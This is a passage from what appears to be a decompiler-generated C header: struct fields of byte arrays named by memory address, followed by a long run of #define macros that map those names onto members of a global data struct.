  unsigned __int8 byte_410158[12];
  unsigned __int8 byte_410164[12]; // its end is not proven
  unsigned __int8 byte_410170[12];
  unsigned __int8 byte_41017c[24];
  unsigned __int8 byte_410194[12]; // its end is not proven
  unsigned __int8 byte_4101a0[16]; // its end is not proven
  unsigned __int8 byte_4101b0[12];
  unsigned __int8 byte_4101bc[12];
  unsigned __int8 byte_4101c8[12];
  unsigned __int8 byte_4101d4[12]; // its end is not proven
  unsigned __int8 byte_4101e0[12];
  unsigned __int8 byte_4101ec[12];
  unsigned __int8 byte_4101f8[12];
  unsigned __int8 byte_410204[16];
  unsigned __int8 byte_410214[12]; // its end is not proven
  unsigned __int8 byte_410220[12];
  unsigned __int8 byte_41022c[12];
  unsigned __int8 byte_410238[12];
  unsigned __int8 byte_410244[12]; // its end is not proven
  unsigned __int8 byte_410250[12];
  unsigned __int8 byte_41025c[24];
  unsigned __int8 byte_410274[16];
  unsigned __int8 byte_410284[12]; // its end is not proven
  unsigned __int8 byte_410290[12];
  unsigned __int8 byte_41029c[12];
  unsigned __int8 byte_4102a8[12];
  unsigned __int8 byte_4102b4[24];
  unsigned __int8 byte_4102cc[16];
  unsigned __int8 byte_4102dc[12];
  unsigned __int8 byte_4102e8[12];
  unsigned __int8 byte_4102f4[12]; // its end is not proven
  unsigned __int8 byte_410300[24];
  unsigned __int8 byte_410318[16];
  unsigned __int8 byte_410328[12];
  unsigned __int8 byte_410334[12]; // its end is not proven
  unsigned __int8 byte_410340[12];
  unsigned __int8 byte_41034c[16];
  unsigned __int8 byte_41035c[12];
  unsigned __int8 byte_410368[12];
  unsigned __int8 byte_410374[12]; // its end is not proven
  unsigned __int8 byte_410380[16]; // its end is not proven
  unsigned __int8 byte_410390[12];
  unsigned __int8 byte_41039c[12];
  unsigned __int8 byte_4103a8[12];
  unsigned __int8 byte_4103b4[12]; // its end is not proven
  unsigned __int8 byte_4103c0[12];
  unsigned __int8 byte_4103cc[12];
  unsigned __int8 byte_4103d8[12];
  unsigned __int8 byte_4103e4[12]; // its end is not proven
  unsigned __int8 byte_4103f0[12];
  unsigned __int8 byte_4103fc[12];
  unsigned __int8 byte_410408[12];
  unsigned __int8 byte_410414[12]; // its end is not proven
  unsigned __int8 byte_410420[12];
  unsigned __int8 byte_41042c[12];
  unsigned __int8 byte_410438[12];
  unsigned __int8 byte_410444[12]; // its end is not proven
  unsigned __int8 byte_410450[12];
  unsigned __int8 byte_41045c[12];
  unsigned __int8 byte_410468[12];
  unsigned __int8 byte_410474[12]; // its end is not proven
  unsigned __int8 byte_410480[12];
  unsigned __int8 byte_41048c[12];
  unsigned __int8 byte_410498[16];
  unsigned __int8 byte_4104a8[8]; // its end is not proven
  unsigned __int8 byte_4104b0[12];
  unsigned __int8 byte_4104bc[12];
  unsigned __int8 byte_4104c8[12];
  unsigned __int8 byte_4104d4[12]; // its end is not proven
  unsigned __int8 byte_4104e0[12];
  unsigned __int8 byte_4104ec[12];
  unsigned __int8 byte_4104f8[12];
  unsigned __int8 byte_410504[12]; // its end is not proven
  unsigned __int8 byte_410510[12];
  unsigned __int8 byte_41051c[12];
  unsigned __int8 byte_410528[12];
  unsigned __int8 byte_410534[12]; // its end is not proven
  unsigned __int8 byte_410540[12];
  unsigned __int8 byte_41054c[12];
  unsigned __int8 byte_410558[12];
  unsigned __int8 byte_410564[12]; // its end is not proven
  unsigned __int8 byte_410570[12];
  unsigned __int8 byte_41057c[24];
  unsigned __int8 byte_410594[24];
  unsigned __int8 byte_4105ac[12];
  unsigned __int8 byte_4105b8[12];
  unsigned __int8 byte_4105c4[12]; // its end is not proven
  unsigned __int8 byte_4105d0[24];
  unsigned __int8 byte_4105e8[12];
  unsigned __int8 byte_4105f4[12]; // its end is not proven
  unsigned __int8 byte_410600[12];
  unsigned __int8 byte_41060c[12];
  unsigned __int8 byte_410618[12];
  unsigned __int8 byte_410624[12]; // its end is not proven
  unsigned __int8 byte_410630[12];
  unsigned __int8 byte_41063c[12];
  unsigned __int8 byte_410648[12];
  unsigned __int8 byte_410654[16];
  unsigned __int8 byte_410664[12]; // its end is not proven
  unsigned __int8 byte_410670[12];
  unsigned __int8 byte_41067c[12];
  unsigned __int8 byte_410688[12];
  unsigned __int8 byte_410694[12]; // its end is not proven
  unsigned __int8 byte_4106a0[12];
  unsigned __int8 byte_4106ac[12];
  unsigned __int8 byte_4106b8[12];
  unsigned __int8 byte_4106c4[12]; // its end is not proven
  unsigned __int8 byte_4106d0[12];
  unsigned __int8 byte_4106dc[12];
  unsigned __int8 byte_4106e8[12];
  unsigned __int8 byte_4106f4[12]; // its end is not proven
  unsigned __int8 byte_410700[12];
  unsigned __int8 byte_41070c[12];
  unsigned __int8 byte_410718[12];
  unsigned __int8 byte_410724[12]; // its end is not proven
  unsigned __int8 byte_410730[12];
  unsigned __int8 byte_41073c[12];
  unsigned __int8 byte_410748[12];
  unsigned __int8 byte_410754[12]; // its end is not proven
  unsigned __int8 byte_410760[12];
  unsigned __int8 byte_41076c[12];
  unsigned __int8 byte_410778[12];
  unsigned __int8 byte_410784[12]; // its end is not proven
  unsigned __int8 byte_410790[12];
  unsigned __int8 byte_41079c[12];
  unsigned __int8 byte_4107a8[12];
  unsigned __int8 byte_4107b4[12]; // its end is not proven
  unsigned __int8 byte_4107c0[12];
  unsigned __int8 byte_4107cc[12];
  unsigned __int8 byte_4107d8[12];
  unsigned __int8 byte_4107e4[12]; // its end is not proven
  unsigned __int8 byte_4107f0[12];
  unsigned __int8 byte_4107fc[12];
  unsigned __int8 byte_410808[12];
  unsigned __int8 byte_410814[12]; // its end is not proven
  unsigned __int8 byte_410820[12];
  unsigned __int8 byte_41082c[12];
  unsigned __int8 byte_410838[12];
  unsigned __int8 byte_410844[12]; // its end is not proven
  unsigned __int8 byte_410850[12];
  unsigned __int8 byte_41085c[12];
  unsigned __int8 byte_410868[12];
  unsigned __int8 byte_410874[12]; // its end is not proven
  unsigned __int8 byte_410880[12];
  unsigned __int8 byte_41088c[12];
  unsigned __int8 byte_410898[12];
  unsigned __int8 byte_4108a4[12]; // its end is not proven
  unsigned __int8 byte_4108b0[12];
  unsigned __int8 byte_4108bc[12];
  unsigned __int8 byte_4108c8[12];
  unsigned __int8 byte_4108d4[12]; // its end is not proven
  unsigned __int8 byte_4108e0[12];
  unsigned __int8 byte_4108ec[12];
  unsigned __int8 byte_4108f8[12];
  unsigned __int8 byte_410904[12]; // its end is not proven
  unsigned __int8 byte_410910[12];
  unsigned __int8 byte_41091c[12];
  unsigned __int8 byte_410928[12];
  unsigned __int8 byte_410934[16];
  unsigned __int8 byte_410944[12]; // its end is not proven
  unsigned __int8 byte_410950[12];
  unsigned __int8 byte_41095c[12];
  unsigned __int8 byte_410968[12];
  unsigned __int8 byte_410974[12]; // its end is not proven
  unsigned __int8 byte_410980[12];
  unsigned __int8 byte_41098c[12];
  unsigned __int8 byte_410998[12];
  unsigned __int8 byte_4109a4[12]; // its end is not proven
  unsigned __int8 byte_4109b0[12];
  unsigned __int8 byte_4109bc[12];
  unsigned __int8 byte_4109c8[12];
  unsigned __int8 byte_4109d4[12]; // its end is not proven
  unsigned __int8 byte_4109e0[12];
  unsigned __int8 byte_4109ec[12];
  unsigned __int8 byte_4109f8[12];
  unsigned __int8 byte_410a04[12]; // its end is not proven
  unsigned __int8 byte_410a10[12];
  unsigned __int8 byte_410a1c[12];
  unsigned __int8 byte_410a28[12];
  unsigned __int8 byte_410a34[12]; // its end is not proven
  unsigned __int8 byte_410a40[16]; // its end is not proven
  unsigned __int8 byte_410a50[16]; // its end is not proven
  unsigned __int8 byte_410a60[16]; // its end is not proven
  unsigned __int8 byte_410a70[12];
  unsigned __int8 byte_410a7c[12];
  unsigned __int8 byte_410a88[12];
  unsigned __int8 byte_410a94[12]; // its end is not proven
  unsigned __int8 byte_410aa0[12];
  unsigned __int8 byte_410aac[12];
  unsigned __int8 byte_410ab8[12];
  unsigned __int8 byte_410ac4[12]; // its end is not proven
  unsigned __int8 byte_410ad0[16]; // its end is not proven
  unsigned __int8 byte_410ae0[16]; // its end is not proven
  unsigned __int8 byte_410af0[16]; // its end is not proven
  unsigned __int8 byte_410b00[16]; // its end is not proven
  unsigned __int8 byte_410b10[16]; // its end is not proven
  unsigned __int8 byte_410b20[16]; // its end is not proven
  unsigned __int8 byte_410b30[12];
  unsigned __int8 byte_410b3c[24];
  unsigned __int8 byte_410b54[24];
  unsigned __int8 byte_410b6c[24];
  unsigned __int8 byte_410b84[24];
  unsigned __int8 byte_410b9c[12];
  unsigned __int8 byte_410ba8[12];
  unsigned __int8 byte_410bb4[12]; // its end is not proven
  unsigned __int8 byte_410bc0[16]; // its end is not proven
  unsigned __int8 byte_410bd0[12];
  unsigned __int8 byte_410bdc[12];
  unsigned __int8 byte_410be8[12];
  unsigned __int8 byte_410bf4[12]; // its end is not proven
  unsigned __int8 byte_410c00[12];
  unsigned __int8 byte_410c0c[12];
  unsigned __int8 byte_410c18[12];
  unsigned __int8 byte_410c24[12]; // its end is not proven
  unsigned __int8 byte_410c30[24];
  unsigned __int8 byte_410c48[24]; // its end is not proven
  unsigned __int8 byte_410c60[12];
  unsigned __int8 byte_410c6c[12];
  unsigned __int8 byte_410c78[16];
  unsigned __int8 byte_410c88[16];
  unsigned __int8 byte_410c98[12];
  unsigned __int8 byte_410ca4[12]; // its end is not proven
  unsigned __int8 byte_410cb0[12];
  unsigned __int8 byte_410cbc[12];
  unsigned __int8 byte_410cc8[12];
  unsigned __int8 byte_410cd4[140]; // its end is not proven
  unsigned __int8 byte_410d60[24];
  void *more_410d78[1];
  unsigned __int8 more_410d7c[172];
  unsigned __int8 byte_410e28[276]; // its end is not proven
  void *more_410f3c[2];
  unsigned __int8 more_410f44[12];
  unsigned __int8 unnamed_410f50[16];
  unsigned __int8 byte_410f60[40]; // its end is not proven
  void *more_410f88[1];
  unsigned __int8 more_410f8c[24];
  void *more_410fa4[2];
  unsigned __int8 more_410fac[28];
  void *more_410fc8[1];
  unsigned __int8 more_410fcc[8];
  void *more_410fd4[1];
  unsigned __int8 more_410fd8[24];
  void *more_410ff0[1];
  unsigned __int8 more_410ff4[8];
  void *more_410ffc[1];
  unsigned __int8 more_411000[24];
  void *more_411018[1];
  unsigned __int8 more_41101c[28];
  void *more_411038[1];
  unsigned __int8 more_41103c[28];
  void *more_411058[1];
  unsigned __int8 more_41105c[28];
  void *more_411078[1];
  unsigned __int8 more_41107c[8];
  void *more_411084[1];
  unsigned __int8 more_411088[24];
  void *more_4110a0[1];
  unsigned __int8 more_4110a4[28];
  void *more_4110c0[1];
  unsigned __int8 more_4110c4[28];
  void *more_4110e0[1];
  unsigned __int8 more_4110e4[28];
  void *more_411100[1];
  unsigned __int8 more_411104[24];
  void *more_41111c[2];
  unsigned __int8 more_411124[24];
  void *more_41113c[2];
  unsigned __int8 more_411144[28];
  void *more_411160[1];
  unsigned __int8 more_411164[28];
  void *more_411180[1];
  unsigned __int8 more_411184[28];
  void *more_4111a0[1];
  unsigned __int8 more_4111a4[28];
  void *more_4111c0[1];
  unsigned __int8 more_4111c4[28];
  void *more_4111e0[1];
  unsigned __int8 more_4111e4[28];
  void *more_411200[1];
  unsigned __int8 more_411204[28];
  void *more_411220[1];
  unsigned __int8 more_411224[28];
  void *more_411240[1];
  unsigned __int8 more_411244[28];
  void *more_411260[1];
  unsigned __int8 more_411264[24];
  void *more_41127c[2];
  unsigned __int8 more_411284[1916];
};
extern struct data_40e1b0 data_40e1b0;
#define byte_40e1b0 data_40e1b0.byte_40e1b0
#define byte_40e1b8 data_40e1b0.byte_40e1b8
#define byte_40e1c0 data_40e1b0.byte_40e1c0
#define byte_40e1c8 data_40e1b0.byte_40e1c8
#define byte_40e1d0 data_40e1b0.byte_40e1d0
#define byte_40e1d8 data_40e1b0.byte_40e1d8
#define byte_40e1e0 data_40e1b0.byte_40e1e0
#define byte_40e1e8 data_40e1b0.byte_40e1e8
#define byte_40e1f8 data_40e1b0.byte_40e1f8
#define byte_40e208 data_40e1b0.byte_40e208
#define byte_40e218 data_40e1b0.byte_40e218
#define byte_40e22c data_40e1b0.byte_40e22c
#define byte_40e240 data_40e1b0.byte_40e240
#define byte_40e250 data_40e1b0.byte_40e250
#define byte_40e264 data_40e1b0.byte_40e264
#define byte_40e26c data_40e1b0.byte_40e26c
#define byte_40e274 data_40e1b0.byte_40e274
#define byte_40e27c data_40e1b0.byte_40e27c
#define byte_40e284 data_40e1b0.byte_40e284
#define byte_40e28c data_40e1b0.byte_40e28c
#define byte_40e294 data_40e1b0.byte_40e294
#define byte_40e29c data_40e1b0.byte_40e29c
#define byte_40e2a4 data_40e1b0.byte_40e2a4
#define byte_40e2ac data_40e1b0.byte_40e2ac
#define byte_40e2b4 data_40e1b0.byte_40e2b4
#define byte_40e2bc data_40e1b0.byte_40e2bc
#define byte_40e2c4 data_40e1b0.byte_40e2c4
#define byte_40e2d4 data_40e1b0.byte_40e2d4
#define byte_40e2e8 data_40e1b0.byte_40e2e8
#define byte_40e2f4 data_40e1b0.byte_40e2f4
#define byte_40e300 data_40e1b0.byte_40e300
#define byte_40e30c data_40e1b0.byte_40e30c
#define byte_40e318 data_40e1b0.byte_40e318
#define byte_40e328 data_40e1b0.byte_40e328
#define byte_40e33c data_40e1b0.byte_40e33c
#define byte_40e34c data_40e1b0.byte_40e34c
#define byte_40e360 data_40e1b0.byte_40e360
#define byte_40e374 data_40e1b0.byte_40e374
#define byte_40e37c data_40e1b0.byte_40e37c
#define byte_40e384 data_40e1b0.byte_40e384
#define byte_40e398 data_40e1b0.byte_40e398
#define byte_40e3c0 data_40e1b0.byte_40e3c0
#define byte_40e3d4 data_40e1b0.byte_40e3d4
#define byte_40e560 data_40e1b0.byte_40e560
#define byte_40e762 data_40e1b0.byte_40e762
#define byte_40e764 data_40e1b0.byte_40e764
#define dword_40ec68 data_40e1b0.dword_40ec68
#define off_40f388 data_40e1b0.off_40f388
#define dword_40f38c data_40e1b0.dword_40f38c
#define byte_40faa8 data_40e1b0.byte_40faa8
#define byte_40fab0 data_40e1b0.byte_40fab0
#define byte_40fab8 data_40e1b0.byte_40fab8
#define byte_40fac0 data_40e1b0.byte_40fac0
#define byte_40fad0 data_40e1b0.byte_40fad0
#define byte_40fad8 data_40e1b0.byte_40fad8
#define byte_40fae0 data_40e1b0.byte_40fae0
#define byte_40fae8 data_40e1b0.byte_40fae8
#define byte_40faf0 data_40e1b0.byte_40faf0
#define byte_40faf8 data_40e1b0.byte_40faf8
#define byte_40fb00 data_40e1b0.byte_40fb00
#define byte_40fb08 data_40e1b0.byte_40fb08
#define byte_40fb10 data_40e1b0.byte_40fb10
#define byte_40fb18 data_40e1b0.byte_40fb18
#define byte_40fb20 data_40e1b0.byte_40fb20
#define byte_40fb28 data_40e1b0.byte_40fb28
#define byte_40fb30 data_40e1b0.byte_40fb30
#define byte_40fb38 data_40e1b0.byte_40fb38
#define byte_40fb40 data_40e1b0.byte_40fb40
#define byte_40fb48 data_40e1b0.byte_40fb48
#define byte_40fb50 data_40e1b0.byte_40fb50
#define byte_40fb58 data_40e1b0.byte_40fb58
#define byte_40fb60 data_40e1b0.byte_40fb60
#define byte_40fb68 data_40e1b0.byte_40fb68
#define byte_40fb70 data_40e1b0.byte_40fb70
#define byte_40fb78 data_40e1b0.byte_40fb78
#define byte_40fb80 data_40e1b0.byte_40fb80
#define byte_40fb88 data_40e1b0.byte_40fb88
#define byte_40fb90 data_40e1b0.byte_40fb90
#define byte_40fb98 data_40e1b0.byte_40fb98
#define byte_40fba0 data_40e1b0.byte_40fba0
#define byte_40fba8 data_40e1b0.byte_40fba8
#define byte_40fbb0 data_40e1b0.byte_40fbb0
#define byte_40fbb8 data_40e1b0.byte_40fbb8
#define byte_40fbc0 data_40e1b0.byte_40fbc0
#define byte_40fbc8 data_40e1b0.byte_40fbc8
#define byte_40fbd0 data_40e1b0.byte_40fbd0
#define byte_40fbd8 data_40e1b0.byte_40fbd8
#define byte_40fbe0 data_40e1b0.byte_40fbe0
#define byte_40fbe8 data_40e1b0.byte_40fbe8
#define byte_40fbf0 data_40e1b0.byte_40fbf0
#define byte_40fbf8 data_40e1b0.byte_40fbf8
#define byte_40fc00 data_40e1b0.byte_40fc00
#define byte_40fc08 data_40e1b0.byte_40fc08
#define byte_40fc10 data_40e1b0.byte_40fc10
#define byte_40fc18 data_40e1b0.byte_40fc18
#define byte_40fc20 data_40e1b0.byte_40fc20
#define byte_40fc28 data_40e1b0.byte_40fc28
#define byte_40fc30 data_40e1b0.byte_40fc30
#define byte_40fc38 data_40e1b0.byte_40fc38
#define byte_40fc40 data_40e1b0.byte_40fc40
#define byte_40fc48 data_40e1b0.byte_40fc48
#define byte_40fc50 data_40e1b0.byte_40fc50
#define byte_40fc58 data_40e1b0.byte_40fc58
#define byte_40fc60 data_40e1b0.byte_40fc60
#define byte_40fc68 data_40e1b0.byte_40fc68
#define byte_40fc70 data_40e1b0.byte_40fc70
#define byte_40fc78 data_40e1b0.byte_40fc78
#define byte_40fc80 data_40e1b0.byte_40fc80
#define byte_40fc88 data_40e1b0.byte_40fc88
#define byte_40fc90 data_40e1b0.byte_40fc90
#define byte_40fc98 data_40e1b0.byte_40fc98
#define byte_40fca0 data_40e1b0.byte_40fca0
#define byte_40fca8 data_40e1b0.byte_40fca8
#define byte_40fcb0 data_40e1b0.byte_40fcb0
#define byte_40fcb8 data_40e1b0.byte_40fcb8
#define byte_40fcc0 data_40e1b0.byte_40fcc0
#define byte_40fcc4 data_40e1b0.byte_40fcc4
#define byte_40fcd0 data_40e1b0.byte_40fcd0
#define byte_40fcdc data_40e1b0.byte_40fcdc
#define byte_40fce8 data_40e1b0.byte_40fce8
#define byte_40fcf4 data_40e1b0.byte_40fcf4
#define byte_40fd00 data_40e1b0.byte_40fd00
#define byte_40fd0c data_40e1b0.byte_40fd0c
#define byte_40fd18 data_40e1b0.byte_40fd18
#define byte_40fd24 data_40e1b0.byte_40fd24
#define byte_40fd30 data_40e1b0.byte_40fd30
#define byte_40fd3c data_40e1b0.byte_40fd3c
#define byte_40fd48 data_40e1b0.byte_40fd48
#define byte_40fd54 data_40e1b0.byte_40fd54
#define byte_40fd60 data_40e1b0.byte_40fd60
#define byte_40fd6c data_40e1b0.byte_40fd6c
#define byte_40fd78 data_40e1b0.byte_40fd78
#define byte_40fd84 data_40e1b0.byte_40fd84
#define byte_40fd90 data_40e1b0.byte_40fd90
#define byte_40fd9c data_40e1b0.byte_40fd9c
#define byte_40fda8 data_40e1b0.byte_40fda8
#define byte_40fdb4 data_40e1b0.byte_40fdb4
#define byte_40fdc0 data_40e1b0.byte_40fdc0
#define byte_40fdcc data_40e1b0.byte_40fdcc
#define byte_40fdd8 data_40e1b0.byte_40fdd8
#define byte_40fde4 data_40e1b0.byte_40fde4
#define byte_40fdf0 data_40e1b0.byte_40fdf0
#define byte_40fdfc data_40e1b0.byte_40fdfc
#define byte_40fe08 data_40e1b0.byte_40fe08
#define byte_40fe14 data_40e1b0.byte_40fe14
#define byte_40fe20 data_40e1b0.byte_40fe20
#define byte_40fe2c data_40e1b0.byte_40fe2c
#define byte_40fe38 data_40e1b0.byte_40fe38
#define byte_40fe44 data_40e1b0.byte_40fe44
#define byte_40fe50 data_40e1b0.byte_40fe50
#define byte_40fe5c data_40e1b0.byte_40fe5c
#define byte_40fe68 data_40e1b0.byte_40fe68
#define byte_40fe74 data_40e1b0.byte_40fe74
#define byte_40fe8c data_40e1b0.byte_40fe8c
#define byte_40fe98 data_40e1b0.byte_40fe98
#define byte_40fea4 data_40e1b0.byte_40fea4
#define byte_40feb0 data_40e1b0.byte_40feb0
#define byte_40febc data_40e1b0.byte_40febc
#define byte_40fec8 data_40e1b0.byte_40fec8
#define byte_40fed4 data_40e1b0.byte_40fed4
#define byte_40fee0 data_40e1b0.byte_40fee0
#define byte_40feec data_40e1b0.byte_40feec
#define byte_40fef8 data_40e1b0.byte_40fef8
#define byte_40ff04 data_40e1b0.byte_40ff04
#define byte_40ff10 data_40e1b0.byte_40ff10
#define byte_40ff1c data_40e1b0.byte_40ff1c
#define byte_40ff28 data_40e1b0.byte_40ff28
#define byte_40ff34 data_40e1b0.byte_40ff34
#define byte_40ff40 data_40e1b0.byte_40ff40
#define byte_40ff58 data_40e1b0.byte_40ff58
#define byte_40ff64 data_40e1b0.byte_40ff64
#define byte_40ff70 data_40e1b0.byte_40ff70
#define byte_40ff7c data_40e1b0.byte_40ff7c
#define byte_40ff88 data_40e1b0.byte_40ff88
#define byte_40ff94 data_40e1b0.byte_40ff94
#define byte_40ffa0 data_40e1b0.byte_40ffa0
#define byte_40ffac data_40e1b0.byte_40ffac
#define byte_40ffb8 data_40e1b0.byte_40ffb8
#define byte_40ffc4 data_40e1b0.byte_40ffc4
#define byte_40ffd0 data_40e1b0.byte_40ffd0
#define byte_40ffdc data_40e1b0.byte_40ffdc
#define byte_40ffe8 data_40e1b0.byte_40ffe8
#define byte_40fff4 data_40e1b0.byte_40fff4
#define byte_410004 data_40e1b0.byte_410004
#define byte_410014 data_40e1b0.byte_410014
#define byte_410024 data_40e1b0.byte_410024
#define byte_410034 data_40e1b0.byte_410034
#define byte_410040 data_40e1b0.byte_410040
#define byte_41004c data_40e1b0.byte_41004c
#define byte_410058 data_40e1b0.byte_410058
#define byte_410064 data_40e1b0.byte_410064
#define byte_410070 data_40e1b0.byte_410070
#define byte_41007c data_40e1b0.byte_41007c
#define byte_410088 data_40e1b0.byte_410088
#define byte_410094 data_40e1b0.byte_410094
#define byte_4100a0 data_40e1b0.byte_4100a0
#define byte_4100ac data_40e1b0.byte_4100ac
#define byte_4100b8 data_40e1b0.byte_4100b8
#define byte_4100d0 data_40e1b0.byte_4100d0
#define byte_4100dc data_40e1b0.byte_4100dc
#define byte_4100f4 data_40e1b0.byte_4100f4
#define byte_410100 data_40e1b0.byte_410100
#define byte_41010c data_40e1b0.byte_41010c
#define byte_410124 data_40e1b0.byte_410124
#define byte_410134 data_40e1b0.byte_410134
#define byte_410140 data_40e1b0.byte_410140
#define byte_41014c data_40e1b0.byte_41014c
#define byte_410158 data_40e1b0.byte_410158
#define byte_410164 data_40e1b0.byte_410164
#define byte_410170 data_40e1b0.byte_410170
#define byte_41017c data_40e1b0.byte_41017c
#define byte_410194 data_40e1b0.byte_410194
#define byte_4101a0 data_40e1b0.byte_4101a0
#define byte_4101b0 data_40e1b0.byte_4101b0
#define byte_4101bc data_40e1b0.byte_4101bc
#define byte_4101c8 data_40e1b0.byte_4101c8
#define byte_4101d4 data_40e1b0.byte_4101d4
#define byte_4101e0 data_40e1b0.byte_4101e0
#define byte_4101ec data_40e1b0.byte_4101ec
#define byte_4101f8 data_40e1b0.byte_4101f8
#define byte_410204 data_40e1b0.byte_410204
#define byte_410214 data_40e1b0.byte_410214
#define byte_410220 data_40e1b0.byte_410220
#define byte_41022c data_40e1b0.byte_41022c
#define byte_410238 data_40e1b0.byte_410238
#define byte_410244 data_40e1b0.byte_410244
#define byte_410250 data_40e1b0.byte_410250
#define byte_41025c data_40e1b0.byte_41025c
#define byte_410274 data_40e1b0.byte_410274
#define byte_410284 data_40e1b0.byte_410284
#define byte_410290 data_40e1b0.byte_410290
#define byte_41029c data_40e1b0.byte_41029c
#define byte_4102a8 data_40e1b0.byte_4102a8
#define byte_4102b4 data_40e1b0.byte_4102b4
#define byte_4102cc data_40e1b0.byte_4102cc
#define byte_4102dc data_40e1b0.byte_4102dc
#define byte_4102e8 data_40e1b0.byte_4102e8
#define byte_4102f4 data_40e1b0.byte_4102f4
#define byte_410300 data_40e1b0.byte_410300
#define byte_410318 data_40e1b0.byte_410318
#define byte_410328 data_40e1b0.byte_410328
#define byte_410334 data_40e1b0.byte_410334
#define byte_410340 data_40e1b0.byte_410340
#define byte_41034c data_40e1b0.byte_41034c
#define byte_41035c data_40e1b0.byte_41035c
#define byte_410368 data_40e1b0.byte_410368
#define byte_410374 data_40e1b0.byte_410374
#define byte_410380 data_40e1b0.byte_410380
#define byte_410390 data_40e1b0.byte_410390
#define byte_41039c data_40e1b0.byte_41039c
#define byte_4103a8 data_40e1b0.byte_4103a8
#define byte_4103b4 data_40e1b0.byte_4103b4
#define byte_4103c0 data_40e1b0.byte_4103c0
#define byte_4103cc data_40e1b0.byte_4103cc
#define byte_4103d8 data_40e1b0.byte_4103d8
#define byte_4103e4 data_40e1b0.byte_4103e4
#define byte_4103f0 data_40e1b0.byte_4103f0
#define byte_4103fc data_40e1b0.byte_4103fc
#define byte_410408 data_40e1b0.byte_410408
#define byte_410414 data_40e1b0.byte_410414
#define byte_410420 data_40e1b0.byte_410420
#define byte_41042c data_40e1b0.byte_41042c
#define byte_410438 data_40e1b0.byte_410438
#define byte_410444 data_40e1b0.byte_410444
#define byte_410450 data_40e1b0.byte_410450
#define byte_41045c data_40e1b0.byte_41045c
#define byte_410468 data_40e1b0.byte_410468
#define byte_410474 data_40e1b0.byte_410474
#define byte_410480 data_40e1b0.byte_410480
#define byte_41048c data_40e1b0.byte_41048c
#define byte_410498 data_40e1b0.byte_410498
#define byte_4104a8 data_40e1b0.byte_4104a8
#define byte_4104b0 data_40e1b0.byte_4104b0
#define byte_4104bc data_40e1b0.byte_4104bc
#define byte_4104c8 data_40e1b0.byte_4104c8
#define byte_4104d4 data_40e1b0.byte_4104d4
#define byte_4104e0 data_40e1b0.byte_4104e0
#define byte_4104ec data_40e1b0.byte_4104ec
#define byte_4104f8 data_40e1b0.byte_4104f8
#define byte_410504 data_40e1b0.byte_410504
#define byte_410510 data_40e1b0.byte_410510
#define byte_41051c data_40e1b0.byte_41051c
#define byte_410528 data_40e1b0.byte_410528
#define byte_410534 data_40e1b0.byte_410534
#define byte_410540 data_40e1b0.byte_410540
#define byte_41054c data_40e1b0.byte_41054c
#define byte_410558 data_40e1b0.byte_410558
#define byte_410564 data_40e1b0.byte_410564
#define byte_410570 data_40e1b0.byte_410570
#define byte_41057c data_40e1b0.byte_41057c
#define byte_410594 data_40e1b0.byte_410594
#define byte_4105ac data_40e1b0.byte_4105ac
#define byte_4105b8 data_40e1b0.byte_4105b8
#define byte_4105c4 data_40e1b0.byte_4105c4
#define byte_4105d0 data_40e1b0.byte_4105d0
#define byte_4105e8 data_40e1b0.byte_4105e8
#define byte_4105f4 data_40e1b0.byte_4105f4
#define byte_410600 data_40e1b0.byte_410600
#define byte_41060c data_40e1b0.byte_41060c
#define byte_410618 data_40e1b0.byte_410618
#define byte_410624 data_40e1b0.byte_410624
#define byte_410630 data_40e1b0.byte_410630
#define byte_41063c data_40e1b0.byte_41063c
#define byte_410648 data_40e1b0.byte_410648
#define byte_410654 data_40e1b0.byte_410654
#define byte_410664 data_40e1b0.byte_410664
#define byte_410670 data_40e1b0.byte_410670
#define byte_41067c data_40e1b0.byte_41067c
#define byte_410688 data_40e1b0.byte_410688
#define byte_410694 data_40e1b0.byte_410694
#define byte_4106a0 data_40e1b0.byte_4106a0
#define byte_4106ac data_40e1b0.byte_4106ac
#define byte_4106b8 data_40e1b0.byte_4106b8
#define byte_4106c4 data_40e1b0.byte_4106c4
#define byte_4106d0 data_40e1b0.byte_4106d0
#define byte_4106dc data_40e1b0.byte_4106dc
#define byte_4106e8 data_40e1b0.byte_4106e8
#define byte_4106f4 data_40e1b0.byte_4106f4
#define byte_410700 data_40e1b0.byte_410700
#define byte_41070c data_40e1b0.byte_41070c
#define byte_410718 data_40e1b0.byte_410718
#define byte_410724 data_40e1b0.byte_410724
#define byte_410730 data_40e1b0.byte_410730
#define byte_41073c data_40e1b0.byte_41073c
#define byte_410748 data_40e1b0.byte_410748
#define byte_410754 data_40e1b0.byte_410754
#define byte_410760 data_40e1b0.byte_410760
#define byte_41076c data_40e1b0.byte_41076c
#define byte_410778 data_40e1b0.byte_410778
#define byte_410784 data_40e1b0.byte_410784
#define byte_410790 data_40e1b0.byte_410790
#define byte_41079c data_40e1b0.byte_41079c
#define byte_4107a8 data_40e1b0.byte_4107a8
#define byte_4107b4 data_40e1b0.byte_4107b4
#define byte_4107c0 data_40e1b0.byte_4107c0
#define byte_4107cc data_40e1b0.byte_4107cc
#define byte_4107d8 data_40e1b0.byte_4107d8
#define byte_4107e4 data_40e1b0.byte_4107e4
#define byte_4107f0 data_40e1b0.byte_4107f0
#define byte_4107fc data_40e1b0.byte_4107fc
#define byte_410808 data_40e1b0.byte_410808
#define byte_410814 data_40e1b0.byte_410814
#define byte_410820 data_40e1b0.byte_410820
#define byte_41082c data_40e1b0.byte_41082c
#define byte_410838 data_40e1b0.byte_410838
#define byte_410844 data_40e1b0.byte_410844
#define byte_410850 data_40e1b0.byte_410850
#define byte_41085c data_40e1b0.byte_41085c
#define byte_410868 data_40e1b0.byte_410868
#define byte_410874 data_40e1b0.byte_410874
#define byte_410880 data_40e1b0.byte_410880
#define byte_41088c data_40e1b0.byte_41088c
#define byte_410898 data_40e1b0.byte_410898
#define byte_4108a4 data_40e1b0.byte_4108a4
#define byte_4108b0 data_40e1b0.byte_4108b0
#define byte_4108bc data_40e1b0.byte_4108bc
#define byte_4108c8 data_40e1b0.byte_4108c8
#define byte_4108d4 data_40e1b0.byte_4108d4
#define byte_4108e0 data_40e1b0.byte_4108e0
#define byte_4108ec data_40e1b0.byte_4108ec
#define byte_4108f8 data_40e1b0.byte_4108f8
#define byte_410904 data_40e1b0.byte_410904
#define byte_410910 data_40e1b0.byte_410910
#define byte_41091c data_40e1b0.byte_41091c
#define byte_410928 data_40e1b0.byte_410928
#define byte_410934 data_40e1b0.byte_410934
#define byte_410944 data_40e1b0.byte_410944
#define byte_410950 data_40e1b0.byte_410950
#define byte_41095c data_40e1b0.byte_41095c
#define byte_410968 data_40e1b0.byte_410968
